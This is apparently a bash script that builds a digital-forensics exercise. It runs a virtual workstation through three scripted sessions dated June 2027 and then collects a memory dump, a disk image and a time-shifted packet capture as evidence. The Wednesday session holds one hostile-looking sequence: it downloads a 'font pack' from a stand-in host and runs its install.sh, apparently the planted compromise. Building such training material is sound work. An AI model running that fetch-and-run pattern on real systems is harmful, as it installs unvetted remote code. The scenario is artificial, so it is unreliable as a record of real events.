#!/bin/bash
# mkweek.sh: play the week of the workstation tw-ws07, then take the
# evidence the way Tidewell's engineer did. About 20 minutes.
#
# The week is compressed: three sessions of a few minutes each, on
# 2, 3 and 4 June 2027. The machine's clock is set to those dates, so
# everything it writes carries them. The packets are captured outside
# the machine, with this container's clock, and are shifted to the
# machine's dates afterwards (editcap -t). Nothing else is edited.
set -e
. /opt/dfir/vmlib.sh
E=/vm/evidence; W=/vm/week
[ -d /vm/evidence ] && chmod -R u+w /vm/evidence
rm -rf /vm/evidence /vm/week; mkdir -p $E $W
net_up
qemu-img create -q -f qcow2 -F qcow2 -b /vm/base.qcow2 $W/disk.qcow2

boot() {        # boot NAME "story time": start the machine and a capture
  tcpdump -i det0 -U -w $W/$1.raw.pcap not port 22 2> /dev/null &
  TD=$!
  sleep 1
  date -u -d "$2" +%s > $W/$1.story
  python3 /opt/dfir/fakenet.py 203.0.113.80 /opt/dfir/www $W/$1.net \
    "$(cat $W/$1.story)" &
  FN=$!
  date +%s.%N > $W/$1.real
  vm_start $W/disk.qcow2 "$2"
  vm_wait_up
  echo "  $1: up"
}

session() {     # session: lines "SECONDS|COMMAND" on stdin, typed in
  while IFS='|' read -r wait line; do
    sleep "$wait"; printf '%s\n' "$line"
  done | $SSH -tt -b 10.38.7.21 ikos@$GUEST > /dev/null 2>&1 || true
}

off() {         # the workstation powers off when nobody uses it
  sleep "$1"
  qmp '{"execute":"system_powerdown"}' > /dev/null
  vm_wait_off; sleep 1; kill $TD $FN; wait $TD $FN 2> /dev/null || true
}

echo "Wednesday 2 June: the font pack"
boot wed 2027-06-02T14:02:10
sleep 35
session <<'S'
6|cd /tmp
9|wget http://static.glyphcache.example/fontpack-2.1.tar.gz
8|tar xzf fontpack-2.1.tar.gz
5|cd fontpack-2.1
4|cat README.txt
13|./install.sh
9|cd
6|rm -rf /tmp/fontpack-2.1 /tmp/fontpack-2.1.tar.gz
14|cat jobs/northquay-belt4.txt
150|exit
S
off 95

echo "Thursday 3 June: a short visit"
boot thu 2027-06-03T06:31:05
sleep 48
session <<'S'
7|ls jobs
9|cat jobs/halden-sorter.txt
11|grep -n scanner jobs/*.txt
125|exit
S
off 80

echo "Friday 4 June: the engineer's call"
boot fri 2027-06-04T11:27:40
sleep 41
session <<'S' &
8|ls jobs
10|cat jobs/northquay-belt4.txt
12|uptime
900|exit
S
SES=$!
sleep 205
# "I had the server save its memory into a file, then I froze it and
# copied its disk." The machine isn't asked; the hypervisor does it.
qmp '{"execute":"dump-guest-memory","arguments":{"paging":false,
  "protocol":"file:/vm/evidence/tw-ws07-memory.elf"}}' > /dev/null
date +%s.%N > $W/fri.dump
qmp '{"execute":"stop"}' > /dev/null
qemu-img convert -U -O raw $W/disk.qcow2 $E/tw-ws07-disk.raw
qmp '{"execute":"quit"}' > /dev/null 2>&1 || true
vm_wait_off; kill $TD $FN $SES 2> /dev/null || true
wait 2> /dev/null || true
net_down

# The firewall's packets: one file, on the machine's dates.
for d in wed thu fri; do
  shift=$(python3 -c \
    "print(round($(cat $W/$d.story) - $(cat $W/$d.real), 6))")
  editcap -t "$shift" $W/$d.raw.pcap $W/$d.pcap
done
mergecap -w $E/fw-tw-ws07.pcap $W/wed.pcap $W/thu.pcap $W/fri.pcap

python3 /opt/dfir/custody.py $E $W > $E/custody.txt
(cd $E && sha256sum tw-ws07-memory.elf tw-ws07-disk.raw fw-tw-ws07.pcap \
  > SHA256SUMS)
# The files carry the time of the hand-over, like the record.
touch -d "2027-06-07 15:40 UTC" $E/*
chmod -R a-w $E
echo "evidence is in $E"
